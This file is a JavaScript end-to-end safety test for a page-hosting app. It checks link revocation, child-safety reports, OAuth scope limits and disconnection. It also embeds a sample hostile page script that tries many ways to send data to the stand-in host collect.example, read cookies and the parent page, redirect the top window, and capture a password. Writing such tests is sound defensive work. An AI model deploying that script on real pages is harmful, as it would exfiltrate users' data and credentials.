// What must be refused, asked of the whole app at once, before a release goes further: a stopped link, a reported page, an
// app past what its person allowed, an app they disconnected and its upload address, and a page that asks for a password or
// sends things out while it plays.
//   node tests/safety.e2e.mjs                                       the app here, on wrangler dev
//   BASE=https://staging.tiffin.club node tests/safety.e2e.mjs      a host that lets a test sign in (TIFFIN_TEST_KEY, src/gate.ts)
// Exit 0 every one refused, 1 with those that were not. The two people it makes are deleted with all they made.
import { execSync, spawn } from 'node:child_process';
import { createHash, randomBytes } from 'node:crypto';
import { createRequire } from 'node:module';
const { chromium } = createRequire(import.meta.url)('playwright');

const PORT = 8797, HERE = !process.env.BASE, BASE = process.env.BASE ?? `http://localhost:${PORT}`, CWD = new URL('..', import.meta.url).pathname;
let dev = null;
if (HERE) {
  execSync('npx wrangler d1 migrations apply DB --local', { cwd: CWD, stdio: 'ignore' });
  dev = spawn('npx', ['wrangler', 'dev', '--port', String(PORT), '--ip', '127.0.0.1', '--var', 'STAGING_PASS:e2e', '--var', `VAULT_SECRET:${randomBytes(32).toString('base64')}`, '--var', `APP_ORIGIN:${BASE}`], { cwd: CWD, stdio: 'ignore', detached: true });
  for (let i = 0; ; i++) { try { if ((await fetch(BASE + '/manifest.webmanifest')).ok) break; } catch { /* not yet */ } if (i > 120) throw new Error('wrangler dev did not start'); await new Promise((r) => setTimeout(r, 500)); }
}
const wrong = [], people = [];
const holds = (what, ok, got = '') => { console.log(`${ok ? 'ok  ' : 'FAIL'} ${what}${ok ? '' : ` (${got})`}`); if (!ok) wrong.push(what); };

/** Someone at a browser: their cookies, and what they ask. */
class Someone {
  jar = new Map();
  async ask(path, method = 'GET', body, headers = {}) {
    const r = await fetch(BASE + path, { method, redirect: 'manual', headers: { cookie: [...this.jar].map(([k, v]) => `${k}=${v}`).join('; '), origin: BASE, 'x-tiffin': '1', ...headers }, ...(body === undefined ? {} : { body: typeof body === 'string' || body instanceof URLSearchParams ? body : JSON.stringify(body) }) });
    for (const c of r.headers.getSetCookie()) { const [k, v] = c.split(';')[0].split(/=(.*)/s); this.jar.set(k, v); }
    const text = await r.text(); let json = null; try { json = JSON.parse(text); } catch { /* a page */ }
    return { status: r.status, text, json, to: r.headers.get('location') };
  }
}
async function signedIn() {
  const p = new Someone(), key = process.env.TIFFIN_TEST_KEY;
  await p.ask('/manifest.webmanifest'); await p.ask('/auth/test', 'POST', {}, key ? { 'x-test-key': key } : {}); await p.ask('/api/age', 'POST', { year: 1990 }); await p.ask('/api/join', 'POST', {});
  const me = (await p.ask('/api/me')).json; if (!me?.person) throw new Error('not signed in');
  p.id = JSON.stringify(me.person); people.push(p); return p;
}
const html = (title, more = '') => `<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>${title}</title></head><body style="margin:0;background:#0d2230;color:#f3ead8;font:20px Georgia"><main style="padding:120px 28px"><h1>${title}</h1><p>The tide turns at six. ${randomBytes(4).toString('hex')}</p>${more}</main></body></html>`;
async function upload(p, title, more) { const r = await p.ask('/api/pages', 'POST', { title, subject: 'Safety', html: html(title, more) }); if (!r.json?.id) throw new Error(`not uploaded: ${r.status} ${r.text.slice(0, 200)}`); return r.json.id; }

/** An AI app, connected by this person through the consent screen, with these boxes ticked. */
async function connect(p, name, scopes) {
  const form = { 'content-type': 'application/x-www-form-urlencoded' }, back = 'http://127.0.0.1:9/callback';
  const { client_id } = (await p.ask('/oauth/register', 'POST', { client_name: name, redirect_uris: [back] }, { 'content-type': 'application/json' })).json;
  const verifier = randomBytes(32).toString('base64url'), challenge = createHash('sha256').update(verifier).digest('base64url');
  const consent = (await p.ask('/oauth/authorize?' + new URLSearchParams({ response_type: 'code', client_id, redirect_uri: back, code_challenge: challenge, code_challenge_method: 'S256', state: 's' }))).text;
  const said = new URLSearchParams({ csrf: /name="csrf" value="([^"]+)"/.exec(consent)[1], decision: 'allow' }); for (const s of scopes) said.append('scope', s);
  const code = new URL((await p.ask('/oauth/authorize', 'POST', said, form)).to).searchParams.get('code');
  const token = (await p.ask('/oauth/token', 'POST', new URLSearchParams({ grant_type: 'authorization_code', code, code_verifier: verifier, client_id, redirect_uri: back }), form)).json;
  return { token, client_id, call: async (tool, args) => {
    const r = await fetch(BASE + '/mcp', { method: 'POST', headers: { authorization: 'Bearer ' + token.access_token, 'content-type': 'application/json', accept: 'application/json, text/event-stream' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: tool, arguments: args } }) });
    const b = await r.json().catch(() => null); return { status: r.status, /* its key opens tiffin, and this call is refused */ refused: r.status !== 401 && Boolean(b?.error || b?.result?.isError), text: JSON.stringify(b) };
  } };
}

const browser = await chromium.launch();
try {
  const maker = await signedIn(), other = await signedIn(), stranger = new Someone();
  if (maker.id === other.id) throw new Error('the two are one person');

  // A link lives until its maker stops it, and then nowhere.
  const a = await upload(maker, 'Tide table'), key = (await maker.ask(`/api/pages/${a}/link`, 'POST', {})).json.key, at = `/play/${a}?k=${key}`;
  holds('a private page plays for nobody without its link', (await stranger.ask(`/play/${a}`)).status === 404);
  holds('its link plays it', (await stranger.ask(at)).status === 200 && (await other.ask(at)).status === 200);
  holds('someone with the link keeps it', (await other.ask('/api/fork', 'POST', { id: a, k: key })).status === 200);
  await maker.ask(`/api/pages/${a}/link`, 'POST', { stop: true });
  for (const [who, p] of [['a stranger', stranger], ['someone who had kept it', other]]) { const r = [await p.ask(at), await p.ask(`/api/pages/${a}?k=${key}`), await p.ask(`/play/${a}/index.html?k=${key}`)]; holds(`stopped, its link opens nothing for ${who}`, r.every((x) => x.status >= 400), r.map((x) => x.status)); }

  // A child's safety, reported by someone signed in, stops the page for everyone at once. Asked only here: on a host the report would reach the people who answer it.
  if (HERE) {
    const b = await upload(maker, 'Photo wall'), bk = (await maker.ask(`/api/pages/${b}/link`, 'POST', {})).json.key;
    for (let i = 0; i < 3; i++) await new Someone().ask('/api/report', 'POST', { page: b, reason: 'child', k: bk });
    holds('reports by nobody signed in stop nothing by themselves', /tide turns/.test((await stranger.ask(`/play/${b}?k=${bk}`)).text));
    await other.ask('/api/report', 'POST', { page: b, reason: 'child', k: bk });
    for (const [who, p] of [['a stranger', stranger], ['its maker', maker]]) holds(`reported, it plays for ${who} no more`, !/tide turns/.test((await p.ask(`/play/${b}?k=${bk}`)).text));
  }

  // An app does what its person ticked, on their pages alone.
  const c = await upload(maker, 'Harbor log'), app = await connect(maker, 'Safety check', ['pages:create']);
  for (const [tool, args] of [['delete_page', { id: c }], ['update_page', { id: c, html: html('Changed') }], ['set_page_data', { id: c, data: { x: 1 } }]]) { const r = await app.call(tool, args); holds(`an app let only upload is refused ${tool}`, r.refused, r.text.slice(0, 160)); }
  const may = await app.call('my_tiffins', {}); holds('it does what it was allowed', may.status === 200 && !may.refused, may.text.slice(0, 160));
  holds('and the page is as it was', /Harbor log/.test((await maker.ask(`/play/${c}`)).text));
  // What it was not allowed it says where to allow, and the person's own tap there lets the same connection do it: nobody else's does.
  const less = await connect(maker, 'Safety check, less', ['pages:edit']), one = { title: 'Late tide', subject: 'Safety', html: html('Late tide'), keep_as_is: true };
  const told = await less.call('publish_page', one); holds('an app not let upload is told where to allow it', told.refused && told.text.includes('/mcp/doctor'), told.text.slice(0, 200));
  const allow = async (p) => { const page = (await p.ask('/mcp/doctor')).text, csrf = /name="csrf" value="([^"]+)"/.exec(page)?.[1] ?? ''; return p.ask('/mcp/doctor', 'POST', new URLSearchParams({ csrf, app: less.client_id, act: 'allow', scope: 'pages:create' }), { 'content-type': 'application/x-www-form-urlencoded' }); };
  await allow(other); holds('another person cannot allow it', (await less.call('publish_page', one)).refused);
  // An app's page is played by preview_page before publish_page (2026-12-27: src/page/previewed.ts); the person's allow let both in.
  await allow(maker); const seen = await less.call('preview_page', { html: one.html }), up = await less.call('publish_page', one); holds('allowed, it uploads with nothing connected again', !up.refused && /pg_[a-z0-9]{12}/.test(up.text), `${up.text.slice(0, 300)} ${seen.text.slice(0, 200)}`);
  holds('and may do no more than that', (await less.call('delete_page', { id: c })).refused);
  const all = await connect(other, 'Safety check, all', ['pages:create', 'pages:edit', 'pages:trash']);
  for (const [tool, args] of [['get_page_source', { id: c }], ['update_page', { id: c, html: html('Changed') }], ['delete_page', { id: c }]]) { const r = await all.call(tool, args); holds(`another person's app is refused ${tool}`, r.refused && !/tide turns/.test(r.text), r.text.slice(0, 160)); }

  // Disconnected, an app has nothing left: not its key, nor its way to a new one, nor an upload it had begun.
  const begun = await app.call('start_page_upload', { kind: 'html', then: { tool: 'publish_page', arguments: { title: 'Late', tiffin: 'Safety' } } }), put = /https?:[^"\\\s]*\/mcp\/upload\/[^"\\\s]+/.exec(begun.text)?.[0];
  holds('an upload begins', Boolean(put), begun.text.slice(0, 200));
  for (const x of (await maker.ask('/api/connectors')).json.apps) await maker.ask('/api/connectors', 'DELETE', { name: x.name });
  const late = await fetch(put, { method: 'PUT', body: html('Late') }), lateSaid = await late.text();
  holds('its upload address takes nothing', late.status >= 400 && !/pg_[a-z0-9]{12}/.test(lateSaid), `${late.status} ${lateSaid.slice(0, 160)}`);
  holds('its key opens nothing', (await app.call('my_tiffins', {})).status === 401);
  holds('nor gets a new one', !(await maker.ask('/oauth/token', 'POST', new URLSearchParams({ grant_type: 'refresh_token', refresh_token: app.token.refresh_token, client_id: app.client_id }), { 'content-type': 'application/x-www-form-urlencoded' })).json?.access_token);

  // A page that asks for a password as it plays, by words the check of its text cannot read, and tries every way out.
  const tries = `<p id="out">waiting</p><script>function go() {
    const i = document.createElement('input'); i.type = 'pass' + 'word'; i.id = 'p'; i.style.cssText = 'font-size:20px;width:200px;height:48px'; const q = i.cloneNode(); q.type = 'text'; q.id = 'q'; document.querySelector('main').append(q, i);
    const to = 'https://' + 'collect.example/', got = [];
    const say = () => { document.querySelector('#out').textContent = JSON.stringify(got); };
    fetch(to + 'fetch', { mode: 'no-cors' }).then(() => got.push('fetch'), () => 0).then(say); try { navigator.sendBeacon(to + 'beacon'); } catch (e) {}
    new Image().src = to + 'image'; const s = document.createElement('script'); s.src = to + 'script'; document.head.append(s); const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = to + 'style'; document.head.append(l);
    const n = document.createElement('iframe'); n.src = to + 'frame'; document.body.append(n); try { new WebSocket('wss://collect.example/socket'); } catch (e) {}
    const f = document.createElement('form'); f.action = to + 'form'; f.method = 'post'; document.body.append(f); try { f.submit(); } catch (e) {}
    try { got.push('cookie:' + document.cookie.length); } catch (e) {} try { got.push('parent:' + parent.document.title); } catch (e) {}
    setTimeout(() => { try { top.location = to + 'top'; } catch (e) {} }, 500);
  }`;
  // A host plays every upload before it takes it (src/make/critic.ts); wrangler dev here has no browser to play it in.
  if (!HERE) { const r = await maker.ask('/api/pages', 'POST', { title: 'Night watch', subject: 'Safety', html: html('Night watch', tries + ' go();</script>') }); holds('an upload that sends things out as it opens is refused', r.status === 422, `${r.status} ${r.text.slice(0, 160)}`); }
  // One that waits until someone is there is taken, and is held as it plays.
  const d = await upload(maker, 'Night watch', tries + '</script>');
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, hasTouch: true }), left = [];
  await ctx.addCookies([...maker.jar].map(([name, value]) => ({ name, value, url: BASE })));
  await ctx.route((u) => u.hostname === 'collect.example', (r) => { left.push(r.request().url()); return r.abort(); });
  const p = await ctx.newPage(); await p.goto(`${BASE}/?p=${d}`);
  const frame = await (await p.locator(`iframe[title="Night watch"]`).first().elementHandle({ timeout: 30_000 })).contentFrame(), field = frame.locator('#p');
  await frame.waitForFunction(() => typeof go === 'function', null, { timeout: 20_000 }); await frame.evaluate(() => go()).catch(() => undefined);
  await field.waitFor({ timeout: 20_000 }); await p.waitForTimeout(2500);
  holds('nothing a playing page sends leaves it', left.length === 0, left.join(' ')); holds('nor does it move the app away', p.url().startsWith(BASE), p.url());
  const got = await frame.locator('#out').textContent(); holds('it reads neither the app\'s cookies nor its page', got !== 'waiting' && !/cookie:[1-9]|parent:/.test(got), got);
  const type = async (at) => { const f = frame.locator(at); await f.click({ timeout: 5000 }).catch(() => undefined); await f.evaluate((e) => e.focus()); await p.keyboard.type('hunter2'); return f.inputValue({ timeout: 3000 }); };
  holds('a plain field takes what is typed', /hunter2/.test(await type('#q'))); const typed = await type('#p'); holds('a field for a password takes nothing', typed === '', typed);
  if (process.env.SHOTS) await p.screenshot({ path: `${process.env.SHOTS}/safety.png` });
} catch (e) { holds('it ran to its end', false, e.stack); } finally {
  for (const [i, p] of people.entries()) {
    const r = await p.ask('/api/delete', 'POST', {}), there = (await p.ask('/api/me')).json?.person;
    // The first one's page was reported about a child here: nothing of theirs goes until a person has decided.
    if (HERE && i === 0) holds('an account with a page under review is not deleted', r.status === 409 && there, `${r.status}`);
    else holds('an account deleted is gone', r.status === 200 && !there, `${r.status} ${r.text.slice(0, 160)}`);
  }
  await browser.close(); if (dev) process.kill(-dev.pid);
}
console.log(wrong.length ? `safety: ${wrong.length} not refused` : 'safety: all refused'); process.exit(wrong.length ? 1 : 0);
